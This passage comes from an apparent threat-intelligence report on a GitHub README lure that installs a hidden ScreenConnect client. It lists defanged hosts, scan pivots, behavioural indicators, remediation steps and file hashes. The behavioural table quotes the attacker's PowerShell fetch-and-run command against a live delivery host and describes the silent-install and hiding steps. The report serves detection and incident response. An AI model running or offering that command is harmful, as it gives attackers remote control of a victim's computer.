| nkrnl[.]cfd | registration and name servers | Shodan | no documented query |
| nkrnl[.]cfd | registration and name servers | Censys | no documented query |
| nkrnl[.]cfd | JARM | Shodan | not collected (needs a connection to the host) |
| nkrnl[.]cfd | JARM | Censys | not collected (needs a connection to the host) |
| viewgit[.]sbs | address and country | Shodan | no documented query |
| viewgit[.]sbs | address and country | Censys | no documented query |
| viewgit[.]sbs | AS number and name | Shodan | no documented query |
| viewgit[.]sbs | AS number and name | Censys | no documented query |
| viewgit[.]sbs | server header | Shodan | no documented query |
| viewgit[.]sbs | server header | Censys | no documented query |
| viewgit[.]sbs | page title | Shodan | not available |
| viewgit[.]sbs | page title | Censys | not available |
| viewgit[.]sbs | HTTP status | Shodan | http.status:200 |
| viewgit[.]sbs | HTTP status | Censys | no documented query |
| viewgit[.]sbs | PTR | Shodan | no documented query |
| viewgit[.]sbs | PTR | Censys | no documented query |
| viewgit[.]sbs | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| viewgit[.]sbs | TLS issuer and valid from | Censys | no documented query |
| viewgit[.]sbs | certificate hash | Shodan | not available from this source |
| viewgit[.]sbs | certificate hash | Censys | not available from this source |
| viewgit[.]sbs | SHA-256 of the main document | Shodan | not available |
| viewgit[.]sbs | SHA-256 of the main document | Censys | not available |
| viewgit[.]sbs | favicon SHA-256 and Shodan form | Shodan | not available |
| viewgit[.]sbs | favicon SHA-256 and Shodan form | Censys | not available |
| viewgit[.]sbs | registration and name servers | Shodan | no documented query |
| viewgit[.]sbs | registration and name servers | Censys | no documented query |
| viewgit[.]sbs | JARM | Shodan | not collected (needs a connection to the host) |
| viewgit[.]sbs | JARM | Censys | not collected (needs a connection to the host) |

### Pivots

| query | kind | run day | public hosts in the results | scans of them | first scan | last scan |
| --- | --- | --- | --- | --- | --- | --- |
| hash: (for cmcfd[.]cfd) | document hash | 2026-12-17 | not run: error page | - | - | - |
| page.ip:"2[.]26[.]150[.]12" | shared address (weak) | 2026-12-17 | broad: not used as a pivot | - | - | - |
| page.apexDomain:cmcfd[.]cfd | sibling name (weak) | 2026-12-17 | cmcfd[.]cfd | 15 | 2026-11-30 | 2026-12-16 |
| hash: (for cmcfd[.]stream) | document hash | 2026-12-17 | not run: error page | - | - | - |
| page.ip:"185[.]161[.]209[.]195" | shared address (weak) | 2026-12-17 | cmcfd[.]stream | 1 | 2026-12-05 | 2026-12-05 |
| page.apexDomain:cmcfd[.]stream | sibling name (weak) | 2026-12-17 | cmcfd[.]stream | 1 | 2026-12-05 | 2026-12-05 |
| hash:87cbf3ab4dd505c535f963915fffd6162154a0f8fbee8813157b8f81295875df | document hash | 2026-12-17 | 2[.]26[.]150[.]12, gitrm[.]sbs, gitsl[.]xyz, gitview[.]sbs, viewgit[.]sbs | 64 | 2026-10-14 | 2026-10-20 |
| page.apexDomain:gitrm[.]sbs | sibling name (weak) | 2026-12-17 | gitrm[.]sbs | 56 | 2026-10-14 | 2026-10-20 |
| page.apexDomain:gitsl[.]xyz | sibling name (weak) | 2026-12-17 | gitsl[.]xyz | 29 | 2026-09-13 | 2026-10-18 |
| page.apexDomain:gitview[.]sbs | sibling name (weak) | 2026-12-17 | gitview[.]sbs | 36 | 2026-10-14 | 2026-10-20 |
| hash: (for kernelscv[.]cfd) | document hash | 2026-12-17 | not run: error page | - | - | - |
| page.apexDomain:kernelscv[.]cfd | sibling name (weak) | 2026-12-17 | kernelscv[.]cfd | 29 | 2026-10-24 | 2026-11-17 |
| page.ip: (for moooooooooooops[.]cv) | shared address (weak) | 2026-12-17 | not run: no address in the scan | - | - | - |
| page.apexDomain:moooooooooooops[.]cv | sibling name (weak) | 2026-12-17 | moooooooooooops[.]cv | 31 | 2026-11-23 | 2026-12-13 |
| page.apexDomain:nkrnl[.]cfd | sibling name (weak) | 2026-12-17 | nkrnl[.]cfd | 16 | 2026-11-19 | 2026-11-30 |
| page.apexDomain: (for relay[.]cmcfd[.]us) | sibling name (weak) | 2026-12-17 | not run: registration not shown | - | - | - |
| page.apexDomain: (for sc[.]cmcfd[.]us) | sibling name (weak) | 2026-12-17 | not run: registration not shown | - | - | - |
| page.apexDomain:viewgit[.]sbs | sibling name (weak) | 2026-12-17 | viewgit[.]sbs | 35 | 2026-10-17 | 2026-10-20 |

### Related names

| name | where | found by |
| --- | --- | --- |
| 2[.]26[.]150[.]12 | in this case | document hash |
| cmcfd[.]cfd | in this case | sibling name |
| cmcfd[.]stream | in this case | shared address, sibling name |
| gitrm[.]sbs | in this case | document hash, sibling name |
| gitsl[.]xyz | in this case | document hash, sibling name |
| gitview[.]sbs | in this case | document hash, sibling name |
| kernelscv[.]cfd | in this case | sibling name |
| moooooooooooops[.]cv | in this case | sibling name |
| nkrnl[.]cfd | in this case | sibling name |
| viewgit[.]sbs | in this case | document hash, sibling name |

Limits: urlscan shows only what somebody scanned, and scans are submitted by third parties; counts are scans, not victims; a hash that matches nothing proves little (scripts served only to non-browser requests are never scanned); shared hosting makes an address pivot weak; the Shodan and Censys strings were not run.

### Reach

We found no figure for how many people opened the page or ran the command. We checked the repository's public counters on GitHub on 2026-12-17 and verified that it had no stars, forks or watchers. GitHub shows page views only to people with write access to a repository, so the counters say nothing about how many people saw it. Each public scan in the tables above was made because a person or a tool submitted an address to urlscan.io, so the number of scans is not a number of victims either.

## Behavioural indicators

These come from reading the ScreenConnect scripts and the installer, and the second group of hosts is not covered. None of them was observed on a running Windows computer.

| Behaviour | Where to look | What it looks like |
|---|---|---|
| A downloaded script run from an administrator PowerShell window | PowerShell script-block logging, where it is switched on | `iex (irm cmcfd[.]stream?t=setup)`, or the same pattern with another host |
| The script restarting itself to gain administrator rights | Process start records, `C:\Windows\Temp` | Only when started without those rights: a copy at `C:\Windows\Temp\CWInstall_*\Installer.ps1` started again with `-ExecutionPolicy Bypass` in a hidden window after each refusal |
| Silent installation of a downloaded installer | Process start records, `C:\Windows\Temp` | `msiexec` with `/qn`, installer fetched from `sc[.]cmcfd[.]us`, log files whose names start with `cw_silent_` and `cw_msi_` |
| Other ScreenConnect clients removed | Services list, the temporary folder of the user who ran it | Happens only after its own client is installed and spares ScreenConnect servers; logs `uninstall-others.log` and `uninstall-others-*.msi.log` |
| Client hidden from installed programs | Registry, the client's uninstall entry | `SystemComponent` set to 1 |
| New remote-control service | Windows services | `ScreenConnect Client (85bd2f1a18c85ac2)`, automatic start, also runs in Safe Mode with Networking |
| Outbound remote-control connection | Firewall and DNS logs | `relay[.]cmcfd[.]us`, port 8041, as written in the installer settings; the name resolved to `185.161.209[.]195` on 2026-12-11 |

## What to do

**If you ran the command**

- Take the computer off the network, and assume that someone could see the screen, use the keyboard and copy files from the moment the command ran.
- From a different device that you trust, change the passwords you used or saved on that computer, starting with e-mail and banking, and sign out every other session. Change your Windows password as well.
- Reinstalling Windows is safer than removing ScreenConnect alone, because whoever had access could have installed more.

**For defenders**

- Search for the service `ScreenConnect Client (85bd2f1a18c85ac2)` and for connections to `cmcfd[.]stream`, `sc[.]cmcfd[.]us`, `relay[.]cmcfd[.]us` and `185.161.209[.]195`, and do not rely on the list of installed programs, where the client is hidden. Finding nothing does not prove that a computer is clean.
- A connection to one of the other hosts in the indicator list points to the second script described under Infrastructure and not to ScreenConnect.
- Keep the `cw_silent_` and `cw_msi_` log files in `C:\Windows\Temp` before a computer is rebuilt, since they show that the script ran and which steps it reached.
- Where ScreenConnect is used for your own support, compare the client code in the service name with your own, and check that your own client is still installed after an incident like this.
- Treat a page that asks people to paste a command into PowerShell to get a game as a warning sign, and tell users the same.

## How this was found

A Groundwork search for GitHub pages built like known lures read this page on 2026-12-05 and did not raise it, because only two accounts carried it and the search then needed three. We found it on 2026-12-11 while looking into why that search had gone quiet, and we have since lowered the bar. Both the account's page and the repository date from 2026-12-05.

## Limits

We downloaded the ScreenConnect scripts and the installer from `cmcfd[.]stream` and `sc[.]cmcfd[.]us` and did not contact the remote-control service on `relay[.]cmcfd[.]us`, port 8041. For the second group we read the scripts and part of the program they start, and we did not analyse the archives of the six other hosts. We cannot say who runs these hosts, what they did on any computer that ran the command or how many people ran it.

## Reading the indicators

- Each host is listed by its role. In the ScreenConnect attack, the delivery host is named in the README command, the installer download host in the second script and the remote-access server in the installer's settings.
- The other hosts belong to the second group described under Infrastructure. Where their rows say first-stage script or next stage, they mean the script from `cmcfd[.]cfd` and its archive.
- The address `2.26.150[.]12` has a row of its own because a public scan of it holds the same page as hosts in that group.
- The files all come from the ScreenConnect attack. They are the first script, the second script both as downloaded and as written to disk in the sandbox, and the installer. On a real Windows computer the hash of the script on disk may differ.
- The installer had the same hash in both of our downloads, but the server may build a new one for each download, so a different hash does not rule it out.

## Indicators

13 indicators, listed in [indicators.csv](indicators.csv).

| Role | Count |
| --- | --- |
| next-stage archive host | 6 |
| command-and-control host | 1 |
| delivery host | 1 |
| host with the same page | 1 |
| installer download host | 1 |
| lure repository | 1 |
| next-stage host | 1 |
| remote-access server | 1 |

## Files

| SHA-256 |
| --- |
| `80272404eb60b1e7f3f91b1590f86f73016d5295dead097181754eae6b46821c` |
| `b0bfdd4e4152c5a8ff46263e4fe3ef81bf4b1365471693fb53050e2d80e231c7` |
| `a2a8d42b3f18418c394af1e777bc346d324841b0b6daa5580085877a49ce5ab2` |
| `fe316d6dc918504afa5062c08a32dfd91a0518b3ef4b5d90d3f028810858addd` |
